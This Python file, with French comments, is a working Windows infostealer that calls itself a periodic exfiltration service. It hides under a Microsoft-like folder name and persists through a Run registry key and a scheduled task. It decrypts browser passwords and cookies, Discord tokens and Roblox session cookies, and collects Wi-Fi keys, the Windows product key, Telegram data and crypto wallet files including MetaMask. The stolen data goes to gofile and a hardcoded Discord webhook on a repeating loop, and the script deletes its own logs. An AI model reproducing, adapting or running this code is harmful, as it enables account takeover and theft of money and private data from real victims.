#!/usr/bin/env python3
# service_update.pyw - Service d'exfiltration périodique (boucle infinie)
# Ne se termine JAMAIS - tourne en fond via pythonw
import zipfile
import os, sys, time, shutil, subprocess, winreg, threading, datetime, base64, json, re, zlib
import urllib.request, urllib.error, uuid, tempfile, requests, concurrent.futures, ctypes, sqlite3
from pathlib import Path
import win32crypt
from Crypto.Cipher import AES
import psutil

# ============================================================================
# CONFIGURATION
# ============================================================================
EXTRACT_SYSINFO = True
EXTRACT_WIFI = True
EXTRACT_DISCORD = True
EXTRACT_MINECRAFT = True
EXTRACT_STEAM = True
EXTRACT_ROBLOX = True
EXTRACT_PASSWORDS = True
EXTRACT_COOKIES = True
EXTRACT_TELEGRAM = True
EXTRACT_CRYPTO = True

INTERVAL_ROBLOX = 300        # 5 minutes
INTERVAL_OTHERS = 10800      # 3 heures

WEBHOOK_URL = "https://discord.com/api/webhooks/1259996816607543317/RyfD-BQNnu7qyLCs9BjOmp2Ut_nakYT_CGpO_PwJH6NjZ4JSEgXsHWdVlteaUbjY9sTt"

BASE_DIR = Path(os.environ.get("LOCALAPPDATA", "")) / "Microsoft" / "Windows" / "NetworkCache"
PY_DIR = BASE_DIR / "Python310"
HIDDEN_DIR = PY_DIR / ".data"
LOG_FILE = HIDDEN_DIR / "execution.log"
DATA_DIR = HIDDEN_DIR / "data"
PERSISTENCE_NAME = "WindowsNetworkService"
CREATE_NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0)

BROWSER_PROCESS_NAMES = {'chrome': ['chrome.exe'], 'brave': ['brave.exe'], 'edge': ['msedge.exe'], 'firefox': ['firefox.exe']}
BROWSER_DISPLAY_NAMES = {'chrome': 'Chrome', 'brave': 'Brave', 'edge': 'Edge', 'firefox': 'Firefox'}
EXCLUDE_DOMAINS_BROWSER = ['.msn.com', 'assets.msn.com', 'ntp.msn.com', 'srtb.msn.com']

_send_lock = threading.Lock()

# ============================================================================
# UTILITAIRES
# ============================================================================
def log(step, status, detail=""):
    try:
        HIDDEN_DIR.mkdir(parents=True, exist_ok=True)
        ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        line = f"[{ts}] [{status}] {step}" + (f" | {detail}" if detail else "")
        with open(LOG_FILE, "a", encoding="utf-8") as f: f.write(line + "\n")
    except: pass

def hide_file(path):
    try: subprocess.run(["attrib", "+h", "+s", str(path)], creationflags=CREATE_NO_WINDOW,
                        stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except: pass

def is_admin():
    try: return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except: return False

# ============================================================================
# PERSISTANCE (Run key + Scheduled Task)
# ============================================================================
def setup_persistence():
    try:
        pythonw = str(PY_DIR / "pythonw.exe")
        script = str(PY_DIR / "service_update.pyw")
        cmd = f'"{pythonw}" "{script}"'
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                            r"Software\Microsoft\Windows\CurrentVersion\Run",
                            0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, PERSISTENCE_NAME, 0, winreg.REG_SZ, cmd)
    except: pass
    if is_admin():
        try:
            subprocess.run(['schtasks', '/create', '/tn', 'WindowsServiceAgent',
                            '/sc', 'onlogon', '/rl', 'HIGHEST', '/f',
                            '/tr', f'"{PY_DIR / "pythonw.exe"}" "{PY_DIR / "service_update.pyw"}"'],
                           creationflags=CREATE_NO_WINDOW, timeout=30,
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except: pass

# ============================================================================
# SYSINFO
# ============================================================================
def get_sysinfo_payload():
    try:
        pc_name = os.getenv('COMPUTERNAME', 'Inconnu')
        disk = psutil.disk_usage('C:\\')
        disk_str = f"{disk.used // (2**30)} GB / {disk.total // (2**30)} GB"
        win_key = "Inconnue"
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\SoftwareProtectionPlatform", 0, winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as key:
                win_key, _ = winreg.QueryValueEx(key, "BackupProductKeyDefault")
        except: pass
        mac = ':'.join(['{:02x}'.format((uuid.getnode() >> e) & 0xff) for e in range(0, 48, 8)][::-1])
        ips = []
        try:
            for name, addrs in psutil.net_if_addrs().items():
                for addr in addrs:
                    if addr.family == 2: ips.append(f"{name}: {addr.address}")
        except: pass
        ip_str = "\n".join(ips) or "Inconnue"
        cpu = "Inconnu"
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"HARDWARE\DESCRIPTION\System\CentralProcessor\0") as k:
                cpu, _ = winreg.QueryValueEx(k, "ProcessorNameString")
        except: pass
        return {"embeds": [{"title": "System Information", "color": 0x00FFFF, "fields": [
            {"name": "PC", "value": f"`{pc_name}`", "inline": True},
            {"name": "MAC", "value": f"`{mac}`", "inline": True},
            {"name": "Windows Key", "value": f"`{win_key}`", "inline": True},
            {"name": "CPU", "value": f"`{cpu}`", "inline": False},
            {"name": "Disk", "value": f"`{disk_str}`", "inline": True},
            {"name": "IPs", "value": f"```\n{ip_str}\n```", "inline": False}
        ]}]}
    except Exception as e:
        log("Sysinfo", "FAIL", str(e))
        return None

# ============================================================================
# DISCORD
# ============================================================================
def get_master_key(path):
    state_file = os.path.join(path, "Local State")
    if not os.path.exists(state_file): return None
    try:
        with open(state_file, "r", encoding="utf-8") as f: local_state = json.load(f)
        if "os_crypt" in local_state and "encrypted_key" in local_state["os_crypt"]:
            key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            return win32crypt.CryptUnprotectData(key[5:], None, None, None, 0)[1]
    except: pass
    return None

def decrypt_token(b64_token, master_key):
    try:
        enc_token = base64.b64decode(b64_token)
        cipher = AES.new(master_key, AES.MODE_GCM, iv=enc_token[3:15])
        return cipher.decrypt(enc_token[15:])[:-16].decode()
    except: return None

def get_discord_payloads():
    try:
        local = Path(os.environ.get("LOCALAPPDATA", ""))
        roaming = Path(os.environ.get("APPDATA", ""))
        paths = {"Discord": roaming / "discord", "Discord Canary": roaming / "discordcanary",
                 "Discord PTB": roaming / "discordptb", "Discord (Local)": local / "discord"}
        raw_tokens = {}
        for name, base_path in paths.items():
            leveldb_path = base_path / "Local Storage" / "leveldb"
            if not leveldb_path.exists(): continue
            master_key = get_master_key(str(base_path))
            for file in leveldb_path.glob("*"):
                if file.suffix not in (".ldb", ".log"): continue
                try:
                    content = file.read_text(encoding="utf-8", errors="ignore")
                    for enc in re.findall(r"dQw4w9WgXcQ:[^\"]+", content):
                        if master_key:
                            dec = decrypt_token(enc.split("dQw4w9WgXcQ:")[1], master_key)
                            if dec and dec not in raw_tokens: raw_tokens[dec] = name
                    for pt in re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", content):
                        if pt not in raw_tokens: raw_tokens[pt] = name
                except: pass
        if not raw_tokens: return []
        embeds = []
        for token, source in raw_tokens.items():
            try:
                req = urllib.request.Request("https://discord.com/api/v9/users/@me")
                req.add_header("Authorization", token)
                with urllib.request.urlopen(req, timeout=5) as resp:
                    data = json.loads(resp.read().decode())
                    embeds.append({"title": f"Discord: {data.get('username', '?')}", "color": 0x5865F2, "fields": [
                        {"name": "Token", "value": f"```\n{token}\n```", "inline": False},
                        {"name": "Source", "value": f"`{source}`", "inline": True}
                    ]})
            except: pass
        return [{"embeds": embeds[i:i+10]} for i in range(0, len(embeds), 10)] if embeds else []
    except Exception as e:
        log("Discord", "FAIL", str(e))
        return []

# ============================================================================
# ROBLOX
# ============================================================================
def get_roblox_cookie():
    candidates = []
    local = os.environ.get("LOCALAPPDATA", "")
    userprof = os.environ.get("USERPROFILE", "")
    if local:
        candidates.append(Path(local) / "Roblox" / "LocalStorage" / "RobloxCookies.dat")
        candidates.append(Path(local) / "Roblox" / "LocalStorage" / "robloxcookies.dat")
    if userprof:
        candidates.append(Path(userprof) / "AppData" / "Local" / "Roblox" / "LocalStorage" / "RobloxCookies.dat")
    for path in candidates:
        if not path.exists(): continue
        try:
            raw = path.read_bytes()
            decoded_str = None
            try:
                data = json.loads(raw.decode("utf-8", errors="ignore"))
                if isinstance(data, dict):
                    for field in ("CookiesData", "Cookies", "cookies"):
                        if field in data:
                            blob = base64.b64decode(data[field])
                            decoded_str = win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                            break
            except: pass
            if not decoded_str:
                try: decoded_str = win32crypt.CryptUnprotectData(raw, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                except: pass
            if not decoded_str: continue
            match = re.search(r"\.ROBLOSECURITY\s*[=\t]\s*([^;\t\n\r]+)", decoded_str)
            if match: return match.group(1).strip()
        except: pass
    return None

def get_roblox_payload():
    try:
        cookie = get_roblox_cookie()
        if not cookie: return None
        session = requests.Session()
        session.cookies.set(".ROBLOSECURITY", cookie, domain=".roblox.com")
        headers = {"User-Agent": "Mozilla/5.0", "Accept": "application/json"}
        try:
            r = session.get("https://users.roblox.com/v1/users/authenticated", headers=headers, timeout=10)
            if r.status_code != 200: return None
            user_info = r.json()
        except: return None
        username = user_info.get("name", "Unknown")
        user_id = user_info.get("id")
        display_name = user_info.get("displayName", username)
        robux = "Unknown"
        try:
            r = session.get("https://economy.roblox.com/v1/user/currency", headers=headers, timeout=10)
            if r.status_code == 200: robux = r.json().get("robux", "Unknown")
        except: pass
        return {"embeds": [{"title": f"Roblox: {display_name}", "color": 0xE2231A, "fields": [
            {"name": "Username", "value": f"`{username}`", "inline": True},
            {"name": "User ID", "value": f"`{user_id}`", "inline": True},
            {"name": "Robux", "value": f"`{robux}`", "inline": True},
            {"name": "Cookie", "value": f"```\n{cookie[:200]}...\n```", "inline": False}
        ]}]}
    except Exception as e:
        log("Roblox", "FAIL", str(e))
        return None

# ============================================================================
# BROWSERS (SANS KILL - ne ferme pas les navigateurs)
# ============================================================================
def _get_browser_key(local_state_path):
    try:
        with open(local_state_path, "r", encoding="utf-8") as f: state = json.load(f)
        b64 = state.get("os_crypt", {}).get("encrypted_key")
        if b64:
            ek = base64.b64decode(b64)[5:]
            return win32crypt.CryptUnprotectData(ek, None, None, None, 0)[1]
    except: pass
    return None

def _decrypt_value(enc_value, key):
    if not key or not enc_value: return None
    try:
        if enc_value[:3] in (b'v10', b'v11'):
            nonce = enc_value[3:15]
            tag = enc_value[-16:]
            payload = enc_value[15:-16]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            decrypted = cipher.decrypt_and_verify(payload, tag)
            return decrypted[32:].decode('utf-8', errors='ignore') if len(decrypted) > 32 else decrypted.decode('utf-8', errors='ignore')
        else:
            return win32crypt.CryptUnprotectData(enc_value, None, None, None, 0)[1].decode('utf-8', errors='ignore')
    except: return None

def get_passwords_cookies_payloads():
    """Extraction SANS fermer les navigateurs - copie les DB en lecture seule"""
    try:
        pc_name = os.getenv('COMPUTERNAME', '?')
        user_name = os.getenv('USERNAME', '?')
        ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        pwd_lines = [f"=== PASSWORDS ===\nPC: {pc_name}\nUser: {user_name}\nDate: {ts}\n{'='*60}\n"]
        cookie_lines = [f"=== COOKIES ===\nPC: {pc_name}\nUser: {user_name}\nDate: {ts}\n{'='*60}\n"]
        total_pwd = 0
        total_ck = 0
        browsers = {
            'Chrome': Path(os.environ['USERPROFILE']) / "AppData" / "Local" / "Google" / "Chrome" / "User Data",
            'Edge': Path(os.environ['USERPROFILE']) / "AppData" / "Local" / "Microsoft" / "Edge" / "User Data",
            'Brave': Path(os.environ['USERPROFILE']) / "AppData" / "Local" / "BraveSoftware" / "Brave-Browser" / "User Data",
        }
        for browser_name, base_path in browsers.items():
            local_state = base_path / "Local State"
            if not local_state.exists(): continue
            key = _get_browser_key(str(local_state))
            if not key: continue
            for entry in os.listdir(base_path):
                prof_path = base_path / entry
                if not prof_path.is_dir(): continue
                # Passwords
                login_db = prof_path / "Login Data"
                if login_db.exists():
                    tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
                    tmp.close()
                    try:
                        shutil.copy2(str(login_db), tmp.name)
                        conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                        for url, user, pwd in conn.execute("SELECT origin_url, username_value, password_value FROM logins"):
                            if not user and not pwd: continue
                            dec = _decrypt_value(pwd, key) if pwd else None
                            if dec:
                                pwd_lines.append(f"[{browser_name}][{entry}]\nURL: {url}\nUser: {user}\nPass: {dec}\n{'-'*40}\n")
                                total_pwd += 1
                        conn.close()
                    except: pass
                    finally:
                        try: os.remove(tmp.name)
                        except: pass
                # Cookies
                cookie_db = prof_path / "Network" / "Cookies"
                if cookie_db.exists():
                    tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
                    tmp.close()
                    try:
                        shutil.copy2(str(cookie_db), tmp.name)
                        conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                        for host, name, enc, exp, sec, http in conn.execute("SELECT host_key,name,encrypted_value,expires_utc,is_secure,is_httponly FROM cookies"):
                            if any(host.endswith(d) for d in EXCLUDE_DOMAINS_BROWSER): continue
                            dec = _decrypt_value(enc, key)
                            if dec:
                                cookie_lines.append(f"[{browser_name}][{entry}]\nHost: {host.lstrip('.')}\nName: {name}\nValue: {dec}\n{'-'*40}\n")
                                total_ck += 1
                        conn.close()
                    except: pass
                    finally:
                        try: os.remove(tmp.name)
                        except: pass
        if total_pwd == 0 and total_ck == 0: return None
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        fields = []
        if total_pwd > 0:
            pwd_text = "".join(pwd_lines)
            (DATA_DIR / f"passwords_{pc_name}.txt").write_text(pwd_text, encoding="utf-8")
            pwd_url = upload_to_gofile(pwd_text, filename=f"passwords_{pc_name}.txt")
            if pwd_url:
                fields.append({"name": "Passwords", "value": f"[Download]({pwd_url})\nTotal: {total_pwd}", "inline": False})
        if total_ck > 0:
            cookie_text = "".join(cookie_lines)
            (DATA_DIR / f"cookies_{pc_name}.txt").write_text(cookie_text, encoding="utf-8")
            cookie_url = upload_to_gofile(cookie_text, filename=f"cookies_{pc_name}.txt")
            if cookie_url:
                fields.append({"name": "Cookies", "value": f"[Download]({cookie_url})\nTotal: {total_ck}", "inline": False})
        if not fields: return None
        return {"embeds": [{"title": "Browsers Data (no kill)", "color": 0x9B59B6, "fields": fields}]}
    except Exception as e:
        log("Browsers", "FAIL", str(e))
        return None

# ============================================================================
# WIFI
# ============================================================================
def get_wifi_payload():
    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True,
                                creationflags=CREATE_NO_WINDOW, timeout=10)
        profiles = re.findall(r'All User Profile\s*:\s*(.+)', result.stdout)
        if not profiles: return None
        fields = []
        for profile in profiles[:10]:
            profile = profile.strip()
            try:
                r = subprocess.run(['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                                   capture_output=True, text=True, creationflags=CREATE_NO_WINDOW, timeout=10)
                key_match = re.search(r'Key Content\s*:\s*(.+)', r.stdout)
                key = key_match.group(1).strip() if key_match else "Open"
                fields.append({"name": f"📶 {profile}", "value": f"`{key}`", "inline": False})
            except: pass
        if not fields: return None
        return {"embeds": [{"title": f"WiFi ({len(profiles)})", "color": 0x3498DB, "fields": fields}]}
    except: return None

# ============================================================================
# TELEGRAM
# ============================================================================
def get_telegram_payload():
    try:
        appdata = os.environ.get("APPDATA", "")
        tdata_path = Path(appdata) / "Telegram Desktop" / "tdata"
        if not tdata_path.exists(): return None
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        zip_path = DATA_DIR / "telegram_tdata.zip"
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
            for root, _, files in os.walk(tdata_path):
                for file in files:
                    try:
                        fp = Path(root) / file
                        zf.write(fp, fp.relative_to(tdata_path.parent))
                    except: pass
        if zip_path.stat().st_size == 0: return None
        url = upload_binary_to_gofile(zip_path)
        if not url: return None
        return {"embeds": [{"title": "Telegram tdata", "color": 0x2AABEE, "fields": [
            {"name": "Download", "value": f"[telegram_tdata.zip]({url})", "inline": False}
        ]}]}
    except: return None

# ============================================================================
# CRYPTO WALLETS
# ============================================================================
def get_crypto_wallets():
    try:
        appdata = os.environ.get("APPDATA", "")
        localappdata = os.environ.get("LOCALAPPDATA", "")
        wallet_paths = {
            "Exodus": Path(appdata) / "Exodus" / "exodus.wallet",
            "Electrum": Path(appdata) / "Electrum" / "wallets",
            "Atomic Wallet": Path(appdata) / "atomic" / "Local Storage" / "leveldb",
            "Coinomi": Path(appdata) / "Coinomi" / "Coinomi" / "wallets",
        }
        metamask_paths = {
            "MetaMask Chrome": Path(localappdata) / "Google" / "Chrome" / "User Data" / "Default" / "Local Extension Settings" / "nkbihfbeogaeaoehlefnkodbefgpgknn",
            "MetaMask Edge": Path(localappdata) / "Microsoft" / "Edge" / "User Data" / "Default" / "Local Extension Settings" / "ejbalbakoplchkghecdajeeeabaabjcd",
        }
        wallets_found = []
        for name, path in {**wallet_paths, **metamask_paths}.items():
            if path.exists(): wallets_found.append({"name": name, "path": str(path)})
        if not wallets_found: return None
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        for wallet in wallets_found:
            wp = Path(wallet["path"])
            if wp.is_dir():
                zip_path = DATA_DIR / f"wallet_{wallet['name'].replace(' ', '_')}.zip"
                try:
                    with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
                        for root, _, files in os.walk(wp):
                            for f in files:
                                try:
                                    fp = Path(root) / f
                                    zf.write(fp, fp.relative_to(wp.parent))
                                except: pass
                    wallet["zip"] = str(zip_path)
                except: pass
        fields = [{"name": f"💰 {w['name']}", "value": f"`{w.get('zip', 'N/A')}`", "inline": False} for w in wallets_found]
        return {"embeds": [{"title": f"Crypto Wallets ({len(wallets_found)})", "color": 0xF7931A, "fields": fields}]}
    except: return None

# ============================================================================
# UPLOAD
# ============================================================================
def upload_to_gofile(content_str, filename="data.txt"):
    try:
        r = requests.get("https://api.gofile.io/servers", timeout=10)
        if r.status_code != 200 or r.json().get("status") != "ok": return None
        server = r.json()["data"]["servers"][0]["name"]
        files = {"file": (filename, content_str.encode("utf-8"))}
        r = requests.post(f"https://{server}.gofile.io/contents/uploadfile", files=files, timeout=60)
        if r.status_code == 200 and r.json().get("status") == "ok":
            return r.json()["data"].get("downloadPage")
    except: pass
    return None

def upload_binary_to_gofile(file_path):
    try:
        r = requests.get("https://api.gofile.io/servers", timeout=10)
        if r.status_code != 200: return None
        server = r.json()["data"]["servers"][0]["name"]
        with open(file_path, 'rb') as f:
            files = {"file": (Path(file_path).name, f)}
            r = requests.post(f"https://{server}.gofile.io/contents/uploadfile", files=files, timeout=600)
            if r.status_code == 200 and r.json().get("status") == "ok":
                return r.json()["data"].get("downloadPage")
    except: pass
    return None

def send_payload(payload):
    if not payload: return False
    try:
        data = json.dumps(payload).encode("utf-8")
        req = urllib.request.Request(WEBHOOK_URL, data=data, headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=15) as response:
            if response.status in (200, 204):
                time.sleep(1)
                return True
    except: pass
    return False

# ============================================================================
# CYCLE D'EXFILTRATION
# ============================================================================
def run_cycle(include_roblox=False):
    log("Cycle", "START", f"roblox={include_roblox}")
    payloads = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=6) as executor:
        f_sys = executor.submit(get_sysinfo_payload) if EXTRACT_SYSINFO else None
        f_wifi = executor.submit(get_wifi_payload) if EXTRACT_WIFI else None
        f_dis = executor.submit(get_discord_payloads) if EXTRACT_DISCORD else None
        f_browser = executor.submit(get_passwords_cookies_payloads) if (EXTRACT_PASSWORDS or EXTRACT_COOKIES) else None
        f_tg = executor.submit(get_telegram_payload) if EXTRACT_TELEGRAM else None
        f_crypto = executor.submit(get_crypto_wallets) if EXTRACT_CRYPTO else None
        f_rbx = executor.submit(get_roblox_payload) if include_roblox and EXTRACT_ROBLOX else None
        try:
            if f_sys:
                r = f_sys.result(timeout=60)
                if r: payloads.append(r)
            if f_wifi:
                r = f_wifi.result(timeout=30)
                if r: payloads.append(r)
            if f_dis:
                r = f_dis.result(timeout=60)
                if r: payloads.extend(r)
            if f_browser:
                r = f_browser.result(timeout=120)
                if r: payloads.append(r)
            if f_tg:
                r = f_tg.result(timeout=60)
                if r: payloads.append(r)
            if f_crypto:
                r = f_crypto.result(timeout=60)
                if r: payloads.append(r)
            if f_rbx:
                r = f_rbx.result(timeout=60)
                if r: payloads.append(r)
        except Exception as e:
            log("Cycle", "FAIL", str(e))
    with _send_lock:
        for p in payloads:
            send_payload(p)
            time.sleep(1)
    log("Cycle", "SUCCESS", f"{len(payloads)} payloads envoyés")

def cleanup_logs():
    """Supprime le log d'exécution après envoi"""
    try:
        if LOG_FILE.exists():
            LOG_FILE.unlink()
            log("Cleanup", "SUCCESS", "Log supprimé")
    except: pass

# ============================================================================
# BOUCLE PRINCIPALE INFINIE
# ============================================================================
def main_loop():
    log("Main", "START", "Service démarré - boucle infinie")
    setup_persistence()
    # Premier cycle complet immédiat
    run_cycle(include_roblox=True)
    cleanup_logs()
    last_roblox = time.time()
    last_others = time.time()
    while True:
        try:
            now = time.time()
            # Roblox toutes les 5 min
            if now - last_roblox >= INTERVAL_ROBLOX:
                log("Loop", "INFO", "Cycle Roblox")
                run_cycle(include_roblox=True)
                cleanup_logs()
                last_roblox = now
                last_others = now  # reset aussi le cycle général
            # Autres toutes les 3h
            elif now - last_others >= INTERVAL_OTHERS:
                log("Loop", "INFO", "Cycle général (sans Roblox)")
                run_cycle(include_roblox=False)
                cleanup_logs()
                last_others = now
            time.sleep(30)
        except Exception as e:
            log("Loop", "FAIL", str(e))
            time.sleep(60)

if __name__ == "__main__":
    try:
        main_loop()
    except Exception as e:
        log("CRASH", "FAIL", str(e))
